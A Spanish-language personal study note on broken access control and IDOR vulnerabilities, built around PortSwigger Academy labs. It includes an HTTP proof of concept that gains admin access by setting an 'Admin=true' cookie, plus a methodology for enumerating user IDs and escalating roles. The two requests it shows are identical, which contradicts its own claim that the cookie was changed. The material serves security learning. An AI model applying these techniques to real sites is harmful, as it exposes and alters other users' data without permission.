---
tags:
  - "#apt"
  - "#HackingWeb"
  - "#vulnerabilidades"
aliases:
  - vulns-web
---
# Definición
- Esta de una categoría que engloba mas vulnerabilidades como `path-traversal` , `csrf` `IDOR` y muchos mas, se trata de un termino genérico que abarca cualquier tipo de error o vulnerabilidad que pueda existir en un sistema, que permita `acceder` o `modificar` datos que estén fuera de los limites o permisos establecidos.
- Ejemplo: Poder acceder o modificar datos que no le pertenecen a el usuario `a` pudiendo ser del usuario `b` o `c`  
## IDOR 
`Insecure Direct Object Reference`, es decir una referencia directa a un objecto no seguro, ocurre cuando la aplicación accede directamente a la información del usuarios sin verificación , basado en la información proporcionada por el usuario, por lo tanto al manipular la entrada proporcionada por el usuario podemos obtener directamente aquellos datos que no nos pertenecen, seremos capaces de acceder o incluso modificar datos que no nos pertenecen. Siendo la palabra `objeto` cualquier tipo de dato como imágenes, documentos, bases de datos etc. 
# Impacto
Se trata de ver si podemos acceder o modificar la información que no nos pertenezca

# Remediación

# Herramientas
- Burp match and replace
- DevTools Inspeccionar
# PoC

Request
```
GET /Admin HTTP/2
Host: 0a620084037d1627818c852500a00058.web-security-academy.net
Cookie: session=tCK5r1b21OL6fVW1AKU6VktY1T0Uttjw; Admin=true
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:151.0) Gecko/20100101 Firefox/151.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: es-MX,es;q=0.9,en-US;q=0.8,en;q=0.7
Accept-Encoding: gzip, deflate, br
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
```
.
Response
```
HTTP/2 401 Unauthorized
Content-Type: text/html; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 5770
```

Cambiando el valor de la cookie ya podemos acceder

Request
```
GET /Admin HTTP/2
Host: 0a620084037d1627818c852500a00058.web-security-academy.net
Cookie: session=tCK5r1b21OL6fVW1AKU6VktY1T0Uttjw; Admin=true
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:151.0) Gecko/20100101 Firefox/151.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: es-MX,es;q=0.9,en-US;q=0.8,en;q=0.7
Accept-Encoding: gzip, deflate, br
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
```

Response
```
HTTP/2 200 OK
Content-Type: text/html; charset=utf-8
Cache-Control: no-cache
X-Frame-Options: SAMEORIGIN
Content-Length: 6096

<!DOCTYPE html>
<html>
<!--LAB_HEAD_START-->
    <head>
        <link href=/resources/labheader/css/academyLabHeader.css rel=stylesheet>
        <link href=/resources/css/labs.css rel=stylesheet>
        <title>User role controlled by request parameter</title>
    </head>
```


Para automatizar esta parte usaremos `match and replace` de burp
![[Pasted image 20260615144754.png]]


# Metodología 
Podemos lograrlo intentando acceder o modificar datos sin iniciar sesión, crear varias cuentas si nos lo permite y ver si usando la cuenta `a` de un usuario podemos modificar o acceder a datos del usuario `b`
- Buscar cookies o campos que puedan tener seteado el valor de si es `admin` o no
- Tomar nota de nombres de variables como `userId` , guardar dicho valor para ver si podemos acceder a la información de ese usuario aunque no seamos dicho usuario, en caso que la información no sea vista a simple vista tener dos cuentas, para conseguir dichos valores y probarlos 
- Cambiar el valor de `id` o cualquier que veamos que se nos asigne a nosotros por valores que puedan pertenecer a otros usuarios como por ejemplo si somos usuario 1049 ver si podemos acceder al 1048,1040… y así viendo en cualquier variable que tenga = puesto que tenemos control sobre ese input y puede no estar sanitizado y acontecer un `IDOR` probar tanto autenticado como sin autenticar 
- Revisar si al momento de mandar la información, o actualizar información los campos que se mandan no se puede agregar algo adicional, como por ejemplo al actualizar un email, pasarle también que el `rolid` sea = 1 dando privilegios administrativos
- Probar cabecera `TRACE` para ver si nos deja ver como se procesan las solicitudes en caso de no ver mas información 

# Comandos

# Payloads
- Cambiar el valor de algo que indique el privilegio del usuario a `admin`, `administrator` o si el caso es que dice `isAdmin` y funciona con valores `true` o `false` colocar `true` y ver si podemos acceder
- Tomar nota de variable como `userId` y guardar dicho valor para ver si podemos acceder a la información de ese usuario aunque no seamos dicho usuario
- Revisar si en la url no aparece alguna forma de ver nuestro usuario y hacer uso de diccionario con potenciales nombres de usuario y ver si podemos ver información desde nuestra cuenta 
# Ejercicios
[[1.- User role controlled by request parameter]]
[[2.- User ID controlled by request parameter, with unpredictable user IDs]]
[[3.- User ID controlled by request parameter with password disclosure]]
[[4.- Insecure direct object references]]
[[5.- User role can be modified in user profile]]
[[6.- Authentication bypass via information disclosure]]

# Referencias

https://portswigger.net/web-security/access-control
